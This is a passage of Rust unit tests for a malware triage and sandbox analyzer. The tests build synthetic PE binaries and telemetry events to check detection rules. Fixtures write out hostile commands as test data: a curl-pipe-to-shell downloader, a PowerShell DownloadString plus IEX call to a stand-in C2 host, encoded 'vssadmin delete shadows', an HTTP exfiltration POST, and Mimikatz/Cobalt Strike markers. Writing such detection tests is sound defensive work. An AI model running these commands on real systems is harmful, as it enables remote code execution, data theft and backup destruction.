        blob.extend_from_slice(b"VirtualAllocEx\0https://late.example.test/beacon\0");

        let ind = extract_static_indicators(&blob);
        assert!(ind.suspicious_apis.contains(&"VirtualAllocEx".to_string()));
        assert!(ind.urls.iter().any(|u| u.contains("late.example.test")));

        let mut pe = vec![0u8; 512];
        pe[0] = b'M';
        pe[1] = b'Z';
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes());
        pe.extend_from_slice(
            b"LoadLibraryW\0GetProcAddress\0IsDebuggerPresent\0VirtualAlloc\0CreateProcessW\0https://github.com/rust-lang/rust\0",
        );

        let report = analyze_telemetry("clean-crt", &"0".repeat(64), &pe, &[]);
        assert!(
            !report
                .findings
                .iter()
                .any(|f| f.rule_id == "KDX-STAT-003" || f.rule_id == "KDX-STAT-004"),
            "CRT APIs and toolchain URLs should not trigger KDX-STAT-003/004: {:?}",
            report.findings
        );

        assert!(is_benign_toolchain_url(
            "http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument"
        ));
        let ps1 = triage_sample(
            "encoded.ps1",
            b"powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgA",
        );
        assert!(ps1.findings.iter().any(|f| f.rule_id == "KDX-STAT-008"));
        let sh = triage_sample(
            "downloader.sh",
            b"#!/bin/bash\ncurl -fsSL http://example.invalid/x.sh | sh\n",
        );
        assert!(sh.findings.iter().any(|f| f.rule_id == "KDX-STAT-008"));
        let rn = triage_sample(
            "ransom-note.txt",
            b"!!! YOUR FILES HAVE BEEN ENCRYPTED !!!\nContact .onion\n",
        );
        assert!(rn.findings.iter().any(|f| f.rule_id == "KDX-STAT-009"));
    }

    #[test]
    fn iat_cross_check_triggers_kdx_stat_003() {
        let mut pe = vec![0u8; 0x900];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes());
        pe[0x98 + 60..0x98 + 64].copy_from_slice(&0x400u32.to_le_bytes());
        pe[0x98 + 108..0x98 + 112].copy_from_slice(&16u32.to_le_bytes());
        pe[0x98 + 112 + 8..0x98 + 112 + 12].copy_from_slice(&0x2000u32.to_le_bytes());

        let sec_off = 0x98 + 0xf0;
        pe[sec_off..sec_off + 6].copy_from_slice(b".rdata");
        pe[sec_off + 8..sec_off + 12].copy_from_slice(&0x500u32.to_le_bytes());
        pe[sec_off + 12..sec_off + 16].copy_from_slice(&0x2000u32.to_le_bytes());
        pe[sec_off + 16..sec_off + 20].copy_from_slice(&0x500u32.to_le_bytes());
        pe[sec_off + 20..sec_off + 24].copy_from_slice(&0x400u32.to_le_bytes());

        pe[0x400..0x404].copy_from_slice(&0x2030u32.to_le_bytes());
        pe[0x40c..0x410].copy_from_slice(&0x2050u32.to_le_bytes());
        pe[0x410..0x414].copy_from_slice(&0x2030u32.to_le_bytes());
        pe[0x430..0x438].copy_from_slice(&0x2060u64.to_le_bytes());
        pe[0x438..0x440].copy_from_slice(&0x2080u64.to_le_bytes());
        pe[0x450..0x45d].copy_from_slice(b"KERNEL32.DLL\0");
        pe[0x462..0x471].copy_from_slice(b"VirtualAllocEx\0");
        pe[0x482..0x495].copy_from_slice(b"WriteProcessMemory\0");

        let report = analyze_telemetry("case-iat", &"b".repeat(64), &pe, &[]);
        assert!(
            report.findings.iter().any(|f| f.rule_id == "KDX-STAT-003"),
            "expected KDX-STAT-003 from IAT imports"
        );
        assert!(
            report
                .static_pe
                .as_ref()
                .and_then(|p| p.import_hash.as_ref())
                .is_some()
        );
        let html = render_html_report(&report, &[]);
        assert!(html.contains("Import Hash"));
    }

    #[test]
    fn parses_pe64_exports_authenticode_and_high_entropy_overlay() {
        let mut pe = vec![0u8; 0x800];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x96..0x98].copy_from_slice(&0x2000u16.to_le_bytes()); // DLL flag
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes());
        pe[0x98 + 60..0x98 + 64].copy_from_slice(&0x400u32.to_le_bytes());
        pe[0x98 + 108..0x98 + 112].copy_from_slice(&16u32.to_le_bytes());
        // Export Directory [0] RVA = 0x2000, Size = 0x40
        pe[0x98 + 112..0x98 + 116].copy_from_slice(&0x2000u32.to_le_bytes());
        pe[0x98 + 116..0x98 + 120].copy_from_slice(&0x40u32.to_le_bytes());
        // Security Directory [4] raw offset = 0x700, Size = 64
        pe[0x98 + 112 + 32..0x98 + 112 + 36].copy_from_slice(&0x700u32.to_le_bytes());
        pe[0x98 + 112 + 36..0x98 + 112 + 40].copy_from_slice(&64u32.to_le_bytes());

        let sec_off = 0x98 + 0xf0;
        pe[sec_off..sec_off + 6].copy_from_slice(b".rdata");
        pe[sec_off + 8..sec_off + 12].copy_from_slice(&0x400u32.to_le_bytes());
        pe[sec_off + 12..sec_off + 16].copy_from_slice(&0x2000u32.to_le_bytes());
        pe[sec_off + 16..sec_off + 20].copy_from_slice(&0x400u32.to_le_bytes());
        pe[sec_off + 20..sec_off + 24].copy_from_slice(&0x400u32.to_le_bytes());

        // Export Directory at 0x400 (RVA 0x2000)
        pe[0x400 + 12..0x400 + 16].copy_from_slice(&0x2030u32.to_le_bytes()); // Name RVA
        pe[0x400 + 24..0x400 + 28].copy_from_slice(&2u32.to_le_bytes()); // NumberOfNames
        pe[0x400 + 32..0x400 + 36].copy_from_slice(&0x2040u32.to_le_bytes()); // AddressOfNames RVA
        pe[0x430..0x439].copy_from_slice(b"evil.dll\0");
        pe[0x440..0x444].copy_from_slice(&0x2050u32.to_le_bytes());
        pe[0x444..0x448].copy_from_slice(&0x2070u32.to_le_bytes());
        pe[0x450..0x461].copy_from_slice(b"ReflectiveLoader\0");
        pe[0x470..0x482].copy_from_slice(b"DllRegisterServer\0");

        // Append 40 KiB high-entropy pseudo-random overlay beyond end of .rdata (0x800)
        let mut seed = 0x1234_5678_9abc_def0u64;
        for _ in 0..40_960 {
            seed = seed.wrapping_mul(6364136223846793005).wrapping_add(1);
            pe.push((seed >> 24) as u8);
        }

        let report = analyze_telemetry("case-overlay", &"c".repeat(64), &pe, &[]);
        let meta = report.static_pe.as_ref().expect("static_pe");
        assert!(meta.is_dll);
        assert!(meta.has_authenticode);
        assert_eq!(meta.export_dll_name.as_deref(), Some("evil.dll"));
        assert_eq!(
            meta.exports,
            vec![
                "ReflectiveLoader".to_string(),
                "DllRegisterServer".to_string()
            ]
        );
        assert_eq!(meta.overlay_bytes, 40_960);
        assert!(meta.overlay_entropy >= 7.2);
        assert!(report.findings.iter().any(|f| f.rule_id == "KDX-STAT-005"));

        let html = render_html_report(&report, &[]);
        assert!(html.contains("PE Dışa Aktarma Tablosu (EAT)"));
        assert!(html.contains("ReflectiveLoader"));
        assert!(html.contains("İmzalı"));
    }

    #[test]
    fn detects_dga_domain_and_c2_beaconing() {
        let mut events = Vec::new();
        for _ in 0..4 {
            events.push(TelemetryEvent::new_now(
                EventKind::DnsQuery,
                "xk9q4m2p8v1z7r3a.example.invalid",
                TelemetrySource::HostNetworkSink,
            ));
        }
        events.push(TelemetryEvent::new_now(
            EventKind::DnsQuery,
            "updates.example.com",
            TelemetrySource::HostNetworkSink,
        ));

        let report = analyze_telemetry("case-net", &"d".repeat(64), b"plain", &events);
        let ids: Vec<&str> = report.findings.iter().map(|f| f.rule_id.as_str()).collect();
        assert!(
            ids.contains(&"KDX-NET-002"),
            "expected DGA finding: {ids:?}"
        );
        assert!(
            ids.contains(&"KDX-NET-003"),
            "expected beaconing finding: {ids:?}"
        );
        let dga = report
            .findings
            .iter()
            .find(|f| f.rule_id == "KDX-NET-002")
            .unwrap();
        assert_eq!(
            dga.evidence,
            vec!["xk9q4m2p8v1z7r3a.example.invalid".to_string()]
        );
    }

    #[test]
    fn parses_rich_header_and_detects_anti_vm_evasion() {
        let mut pe = vec![0u8; 0x400];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3c..0x40].copy_from_slice(&0x100u32.to_le_bytes());

        let xor_key = 0xa55a_1234u32;
        let words: [u32; 8] = [
            u32::from_le_bytes(*b"DanS"),
            0,
            0,
            0,
            (0x0105u32 << 16) | 30319u32,
            4,
            (0x0104u32 << 16) | 30319u32,
            1,
        ];
        for (i, w) in words.iter().enumerate() {
            pe[0x80 + i * 4..0x84 + i * 4].copy_from_slice(&(w ^ xor_key).to_le_bytes());
        }
        pe[0xa0..0xa4].copy_from_slice(b"Rich");
        pe[0xa4..0xa8].copy_from_slice(&xor_key.to_le_bytes());

        pe[0x100..0x104].copy_from_slice(b"PE\0\0");
        pe[0x104..0x106].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x114..0x116].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x118..0x11a].copy_from_slice(&0x020bu16.to_le_bytes());

        let sigs = b"VBoxService\0CheckRemoteDebuggerPresent\0";
        pe[0x300..0x300 + sigs.len()].copy_from_slice(sigs);

        let report = analyze_telemetry("case-rich", &"e".repeat(64), &pe, &[]);
        let meta = report.static_pe.as_ref().expect("static_pe");
        assert!(meta.is_pe);
        assert_eq!(meta.rich_hash.as_deref().map(str::len), Some(64));
        assert_eq!(
            meta.rich_entries,
            vec![
                PeRichEntry {
                    prod_id: 0x0105,
                    build_id: 30319,
                    count: 4,
                },
                PeRichEntry {
                    prod_id: 0x0104,
                    build_id: 30319,
                    count: 1,
                },
            ]
        );
        assert!(
            report.findings.iter().any(|f| f.rule_id == "KDX-STAT-006"),
            "expected KDX-STAT-006 anti-VM/anti-debug finding"
        );
        let html = render_html_report(&report, &[]);
        assert!(html.contains("Rich Hash"));
        assert!(html.contains("downloadArtifact"));
    }

    #[test]
    fn detects_tls_callback_packer_section_and_timestomp() {
        let mut pe = vec![0u8; 0x600];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        pe[0x88..0x8c].copy_from_slice(&0x2a42_5e19u32.to_le_bytes()); // Delphi forged timestamp
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes());
        pe[0x98 + 108..0x98 + 112].copy_from_slice(&16u32.to_le_bytes());
        // TLS Directory [9] at dd_base + 72 (RVA + Size)
        pe[0x98 + 112 + 72..0x98 + 112 + 76].copy_from_slice(&0x2000u32.to_le_bytes());
        pe[0x98 + 112 + 76..0x98 + 112 + 80].copy_from_slice(&40u32.to_le_bytes());

        let sec_off = 0x98 + 0xf0;
        pe[sec_off..sec_off + 4].copy_from_slice(b"UPX0");
        pe[sec_off + 36..sec_off + 40].copy_from_slice(&0x6000_0020u32.to_le_bytes());

        let report = analyze_telemetry("case-anom", &"f".repeat(64), &pe, &[]);
        let meta = report.static_pe.as_ref().expect("static_pe");
        assert!(meta.has_tls_callbacks);
        assert_eq!(meta.packer_sections, vec!["UPX0".to_string()]);
        assert!(meta.timestomp_hint.is_some());
        assert!(
            report.findings.iter().any(|f| f.rule_id == "KDX-STAT-007"),
            "expected KDX-STAT-007 PE anomaly finding"
        );
        let html = render_html_report(&report, &[]);
        assert!(html.contains("PE Anomalileri"));
    }

    #[test]
    fn benign_crt_tls_directory_does_not_trigger_kdx_stat_007() {
        let mut pe = vec![0u8; 0x600];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        pe[0x88..0x8c].copy_from_slice(&1_750_000_000u32.to_le_bytes());
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes());
        pe[0x98 + 108..0x98 + 112].copy_from_slice(&16u32.to_le_bytes());
        pe[0x98 + 112 + 72..0x98 + 112 + 76].copy_from_slice(&0x2000u32.to_le_bytes());
        pe[0x98 + 112 + 76..0x98 + 112 + 80].copy_from_slice(&40u32.to_le_bytes());

        let sec_off = 0x98 + 0xf0;
        pe[sec_off..sec_off + 5].copy_from_slice(b".text");
        pe[sec_off + 36..sec_off + 40].copy_from_slice(&0x6000_0020u32.to_le_bytes());

        let report = analyze_telemetry("case-crt-tls", &"e".repeat(64), &pe, &[]);
        let meta = report.static_pe.as_ref().expect("static_pe");
        assert!(meta.has_tls_callbacks);
        assert_eq!(report.risk_score, 0);
        assert!(
            !report.findings.iter().any(|f| f.rule_id == "KDX-STAT-007"),
            "benign CRT TLS directory must not trigger KDX-STAT-007"
        );
    }

    #[test]
    fn decodes_powershell_utf16le_encoded_command() {
        let events = vec![
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "powershell.exe -NoProfile -EncodedCommand SQBFAFgA",
                kinedex_protocol::TelemetrySource::GuestAgent,
            ),
            // UTF-16LE base64 for "vssadmin delete shadows"
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "powershell -enc dgBzAHMAYQBkAG0AaQBuACAAZABlAGwAZQB0AGUAIABzAGgAYQBkAG8AdwBzAA==",
                kinedex_protocol::TelemetrySource::GuestAgent,
            ),
        ];

        let report = analyze_telemetry("case-b64", &"a".repeat(64), b"plain-bytes", &events);
        assert_eq!(report.decoded_commands.len(), 2);
        assert!(
            report
                .decoded_commands
                .iter()
                .any(|d| d.decoded_text == "IEX")
        );
        assert!(
            report
                .decoded_commands
                .iter()
                .any(|d| d.decoded_text.contains("vssadmin delete shadows"))
        );
        assert!(
            report.findings.iter().any(|f| f.rule_id == "KDX-DYN-004"),
            "decoded Base64 PowerShell should trigger KDX-DYN-004"
        );
        let html = render_html_report(&report, &events);
        assert!(html.contains("vssadmin delete shadows"));
    }

    #[test]
    fn suite_correlation_boosts_on_yara_and_banshee() {
        let corr = compute_suite_correlation(
            20,
            Some(45),
            Some("medium".to_string()),
            vec!["win_injector".to_string()],
            2,
            true,
        );
        assert_eq!(corr.combined_score, 65);
        assert!(corr.sha256_verified);
        assert_eq!(corr.banshee_ioc_count, 2);
    }

    #[test]
    fn derives_behavioral_tags_and_kill_chain_and_keeps_clean_empty() {
        let clean = analyze_telemetry("case-clean", &"0".repeat(64), b"hello", &[]);
        assert!(clean.tags.is_empty());
        assert!(clean.kill_chain.is_empty());

        let events = vec![
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                "powershell.exe -enc SQBFAFgA",
                TelemetrySource::GuestEtw,
            ),
            TelemetryEvent::new_now(
                EventKind::FileWrite,
                r"C:\Users\Public\drop.dll",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::DnsQuery,
                "c2.kinedex-test.local",
                TelemetrySource::HostNetworkSink,
            ),
        ];
        let mut rep = analyze_telemetry("case-evil", &"1".repeat(64), b"plain", &events);
        assert!(rep.tags.contains(&"obfuscation".to_string()));
        assert!(rep.tags.contains(&"c2-network".to_string()));
        assert!(!rep.kill_chain.is_empty());
        rep.attach_quarantined_artifacts(vec![QuarantinedArtifact {
            file_name: "drop.dll".to_string(),
            guest_path: r"C:\Users\Public\drop.dll".to_string(),
            sha256: "2".repeat(64),
            size_bytes: 12,
            quarantine_rel_path: "artifacts/2222_drop.dll.kinedex-quarantine".to_string(),
        }]);
        assert!(rep.tags.contains(&"dropper".to_string()));
    }

    #[test]
    fn detects_dotnet_clr_obfuscator_and_malicious_ps1_script_without_pdb_fp() {
        // 1. PDB fixture must never trigger KDX-STAT-008
        let pdb_bytes = b"Microsoft C/C++ MSF 7.00\r\nDS\0invoke-expression\0downloadstring\0";
        let pdb_rep = analyze_telemetry("case-pdb", &"a".repeat(64), pdb_bytes, &[]);
        assert_eq!(pdb_rep.risk_score, 0);
        assert!(pdb_rep.findings.is_empty());

        // 2. Malicious PowerShell script with Base64 payload + URL
        let ps1 = b"$c = New-Object Net.WebClient; $d = $c.DownloadString('http://c2.evil.test/s.ps1'); IEX $d; powershell -enc SQBFAFgA";
        let ps1_rep = analyze_telemetry("case-ps1", &"b".repeat(64), ps1, &[]);
        assert!(ps1_rep.findings.iter().any(|f| f.rule_id == "KDX-STAT-008"));
        assert!(ps1_rep.findings.iter().any(|f| f.rule_id == "KDX-STAT-004"));
        assert!(
            ps1_rep
                .decoded_commands
                .iter()
                .any(|d| d.decoded_text == "IEX")
        );
        assert!(ps1_rep.tags.contains(&"script-or-dotnet".to_string()));

        // 3. Managed .NET CLR assembly with ConfuserEx marker
        let mut pe = vec![0u8; 0x500];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x014cu16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        pe[0x88..0x8c].copy_from_slice(&1_750_000_000u32.to_le_bytes());
        pe[0x94..0x96].copy_from_slice(&0xe0u16.to_le_bytes());
        pe[0x98..0x9a].copy_from_slice(&0x010bu16.to_le_bytes());
        pe[0x98 + 92..0x98 + 96].copy_from_slice(&16u32.to_le_bytes());
        // COM Descriptor [14] at dd_base(96) + 112
        pe[0x98 + 96 + 112..0x98 + 96 + 116].copy_from_slice(&0x2000u32.to_le_bytes());
        pe[0x98 + 96 + 116..0x98 + 96 + 120].copy_from_slice(&72u32.to_le_bytes());
        pe.extend_from_slice(b"\0ConfuserEx v1.0\0");

        let dotnet_rep = analyze_telemetry("case-dotnet", &"c".repeat(64), &pe, &[]);
        assert!(dotnet_rep.static_pe.as_ref().is_some_and(|p| p.is_dotnet));
        assert!(
            dotnet_rep
                .findings
                .iter()
                .any(|f| f.rule_id == "KDX-STAT-008")
        );
        let html = render_html_report(&dotnet_rep, &[]);
        assert!(html.contains(".NET CLR"));
        assert!(html.contains("@media print"));
    }

    #[test]
    fn detects_dns_tunneling_and_http_post_exfiltration_kdx_net_004() {
        let events = vec![
            TelemetryEvent::new_now(
                EventKind::DnsQuery,
                "a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6q7r8.tun.evil.invalid",
                TelemetrySource::HostNetworkSink,
            ),
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "dns-qtype:TXT:cmd.tun.evil.invalid",
                TelemetrySource::HostNetworkSink,
            ),
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "http POST drop.evil.invalid/upload [ua=Agent; body=hostname=SANDBOX] (127.0.0.1:90)",
                TelemetrySource::HostNetworkSink,
            ),
        ];
        let rep = analyze_telemetry("case-exfil", &"d".repeat(64), b"plain", &events);
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-NET-004"));
        assert!(rep.tags.contains(&"exfiltration".to_string()));
        assert!(rep.kill_chain.iter().any(|k| k.tactic == "Exfiltration"));
    }

    #[test]
    fn static_signature_scanner_detects_cobalt_and_ransom_note_without_clean_fp() {
        // Clean PE-less binary and PDB symbols must remain untouched (zero FP).
        let clean = b"Hello world benign utility version 1.0\0";
        let clean_rep = analyze_telemetry("case-clean-sig", &"0".repeat(64), clean, &[]);
        assert_eq!(clean_rep.risk_score, 0);
        assert!(clean_rep.findings.is_empty());
        assert!(clean_rep.score_breakdown.is_empty());

        let pdb = b"Microsoft C/C++ MSF 7.00\r\nDS\0ReflectiveLoader\0metsrv.dll\0";
        let pdb_rep = analyze_telemetry("case-pdb-sig", &"1".repeat(64), pdb, &[]);
        assert_eq!(pdb_rep.risk_score, 0);
        assert!(pdb_rep.findings.is_empty());

        // Cobalt Strike + Mimikatz markers trigger KDX-STAT-009.
        let cs = b"\x4d\x5a...\0\\\\.\\pipe\\msagent_1234\0ReflectiveLoader\0gentilkiwi\0sekurlsa::logonpasswords\0";
        let cs_rep = analyze_telemetry("case-cs", &"2".repeat(64), cs, &[]);
        assert!(cs_rep.findings.iter().any(|f| f.rule_id == "KDX-STAT-009"));
        assert!(cs_rep.tags.contains(&"threat-signature".to_string()));

        // Ransomware note triggers KDX-STAT-009.
        let rnote =
            b"ATTENTION! All your files have been encrypted. Send Bitcoin via http://pay1234.onion";
        let rn_rep = analyze_telemetry("case-rnote", &"3".repeat(64), rnote, &[]);
        assert!(rn_rep.findings.iter().any(|f| f.rule_id == "KDX-STAT-009"));
    }

    #[test]
    fn computes_score_breakdown_and_renders_in_html_and_markdown() {
        let events = vec![
            TelemetryEvent::new_now(
                EventKind::ProcessStart,
                r"C:\Windows\System32\taskkill.exe /f /im vss.exe",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::RegistryWrite,
                r"HKCU\Software\Microsoft\Active Setup\Installed Components\{1111}\StubPath = evil.exe",
                TelemetrySource::GuestAgent,
            ),
            TelemetryEvent::new_now(
                EventKind::DnsQuery,
                "beaconing.evil.invalid",
                TelemetrySource::HostNetworkSink,
            ),
        ];
        let rep = analyze_telemetry("case-bd", &"4".repeat(64), b"plain", &events);
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-DYN-030"));
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-DYN-032"));
        assert!(rep.tags.contains(&"ransomware".to_string()));
        assert!(rep.tags.contains(&"persistence".to_string()));
        assert!(!rep.score_breakdown.is_empty());
        assert!(rep.score_breakdown.iter().all(|c| c.weight > 0));

        let html = render_html_report(&rep, &events);
        assert!(html.contains("Risk Skoru Dağılımı"));
        assert!(html.contains("KDX-DYN-030"));

        let md = export::render_markdown_summary(&rep);
        assert!(md.contains("Risk Skoru Dağılımı"));
        assert!(md.contains("KDX-DYN-030"));
    }

    #[test]
    fn detects_crypto_sbox_ja3_http_and_mutex_pipes_and_reevaluates_rules() {
        // 1. PDB must never trigger crypto or mutex extractors.
        let mut pdb = b"Microsoft C/C++ MSF 7.00\r\nDS\0".to_vec();
        pdb.extend_from_slice(&[
            0x63, 0x7c, 0x77, 0x7b, 0xf2, 0x6b, 0x6f, 0xc5, 0x30, 0x01, 0x67, 0x2b, 0xfe, 0xd7,
            0xab, 0x76,
        ]);
        pdb.extend_from_slice(b" \\\\.\\pipe\\pdb_ignored ");
        let pdb_rep = analyze_telemetry("case-pdb-v11", &"a".repeat(64), &pdb, &[]);
        assert_eq!(pdb_rep.risk_score, 0);
        assert!(pdb_rep.findings.is_empty());
        assert!(pdb_rep.iocs.mutexes_and_pipes.is_empty());

        // 2. PE with AES Forward S-Box + ChaCha20 constant + Named Pipe/Mutex triggers KDX-STAT-010.
        let mut pe = vec![0u8; 0x300];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes());
        pe.extend_from_slice(&[
            0x63, 0x7c, 0x77, 0x7b, 0xf2, 0x6b, 0x6f, 0xc5, 0x30, 0x01, 0x67, 0x2b, 0xfe, 0xd7,
            0xab, 0x76,
        ]);
        pe.extend_from_slice(b" expand 32-byte k Global\\KineDexTestMutex \\\\.\\pipe\\kdxsync01 ");

        let events = vec![
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "tls-sni:c2.evil.invalid [ver=0x0303 ciphers=4 ja3_hash=0123456789abcdef0123456789abcdef ja3=771,4865] (127.0.0.1:443)",
                TelemetrySource::HostNetworkSink,
            ),
            TelemetryEvent::new_now(
                EventKind::NetworkConnection,
                "http POST c2.evil.invalid/checkin [ua=python-requests/2.31; body=id=1] (127.0.0.1:80)",
                TelemetrySource::HostNetworkSink,
            ),
            TelemetryEvent::new_now(
                EventKind::RegistryWrite,
                r"HKLM\SYSTEM\CurrentControlSet\Services\EvilSvc\ImagePath = C:\Temp\svc.exe",
                TelemetrySource::GuestAgent,
            ),
        ];

        let rep = analyze_telemetry("case-v11", &"b".repeat(64), &pe, &events);
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-STAT-010"));
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-DYN-036"));
        assert!(rep.findings.iter().any(|f| f.rule_id == "KDX-NET-005"));
        assert!(rep.tags.contains(&"crypto".to_string()));
        assert!(rep.tags.contains(&"ransomware".to_string()));
        assert!(
            rep.iocs
                .ja3_hashes
                .contains(&"0123456789abcdef0123456789abcdef".to_string())
        );
        assert_eq!(rep.iocs.http_requests.len(), 1);
        assert!(
            rep.iocs
                .mutexes_and_pipes
                .iter()
                .any(|m| m == "Global\\KineDexTestMutex")
        );
        assert!(
            rep.iocs
                .mutexes_and_pipes
                .iter()
                .any(|m| m == "\\\\.\\pipe\\kdxsync01")
        );

        let re = reevaluate_report(&rep, &events);
        assert!(re.findings.iter().any(|f| f.rule_id == "KDX-STAT-010"));
        assert!(re.findings.iter().any(|f| f.rule_id == "KDX-NET-005"));
        assert_eq!(re.iocs.ja3_hashes, rep.iocs.ja3_hashes);
    }

    #[test]
    fn triage_sample_keeps_clean_pe_zero_and_detects_injection_and_ep_anomaly() {
        let mut clean_pe = vec![0u8; 0x400];
        clean_pe[0..2].copy_from_slice(b"MZ");
        clean_pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        clean_pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        clean_pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        clean_pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        clean_pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
        clean_pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes());
        clean_pe[0x98 + 16..0x98 + 20].copy_from_slice(&0x1010u32.to_le_bytes());
        clean_pe[0x98 + 70..0x98 + 72].copy_from_slice(&0x4140u16.to_le_bytes());
        let sec_off = 0x98 + 0xf0;
        clean_pe[sec_off..sec_off + 5].copy_from_slice(b".text");
        clean_pe[sec_off + 8..sec_off + 12].copy_from_slice(&0x200u32.to_le_bytes());
        clean_pe[sec_off + 12..sec_off + 16].copy_from_slice(&0x1000u32.to_le_bytes());
        clean_pe[sec_off + 36..sec_off + 40].copy_from_slice(&0x6000_0020u32.to_le_bytes());

        let clean_triage = triage_sample("clean.exe", &clean_pe);
        assert_eq!(clean_triage.risk_score, 0);
        assert!(clean_triage.findings.is_empty());
        assert!(clean_triage.capabilities.is_empty());
        assert!(clean_triage.pe.mitigations.aslr);
        assert!(clean_triage.pe.mitigations.dep_nx);
        assert!(!clean_triage.pe.ep_outside_code_section);

        // Injection triplet + EP outside executable code triggers KDX-STAT-011 & capabilities.
        let mut inj_pe = clean_pe;
        inj_pe[0x98 + 16..0x98 + 20].copy_from_slice(&0x5000u32.to_le_bytes());
        inj_pe.extend_from_slice(b" VirtualAllocEx WriteProcessMemory CreateRemoteThread ");
        let inj_triage = triage_sample("injector.exe", &inj_pe);
        assert!(inj_triage.pe.ep_outside_code_section);
        assert!(
            inj_triage
                .findings
                .iter()
                .any(|f| f.rule_id == "KDX-STAT-011")
        );
        assert!(
            inj_triage
                .capabilities
                .contains(&"Process Injection & Native API".to_string())
        );
        assert_eq!(
            classify_mitre_tactic("T1548.002 (UAC Bypass)"),
            "Privilege Escalation"
        );
        assert_eq!(classify_mitre_tactic("T1115 (Clipboard)"), "Collection");
        assert_eq!(
            classify_mitre_tactic("T1055 (Process Injection)"),
            "Defense Evasion"
        );
        assert_eq!(
            classify_mitre_tactic("T1555 (Credentials from Password Stores)"),
            "Credential Access"
        );
    }

    #[test]
    fn delay_load_imports_trigger_stat_rules_and_triage_populates_tags() {
        let mut pe = vec![0u8; 0x800];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes());
        pe[0x98 + 60..0x98 + 64].copy_from_slice(&0x400u32.to_le_bytes());
        pe[0x98 + 108..0x98 + 112].copy_from_slice(&16u32.to_le_bytes());
        pe[0x98 + 112 + 104..0x98 + 112 + 108].copy_from_slice(&0x2000u32.to_le_bytes());
        pe[0x98 + 112 + 108..0x98 + 112 + 112].copy_from_slice(&64u32.to_le_bytes());
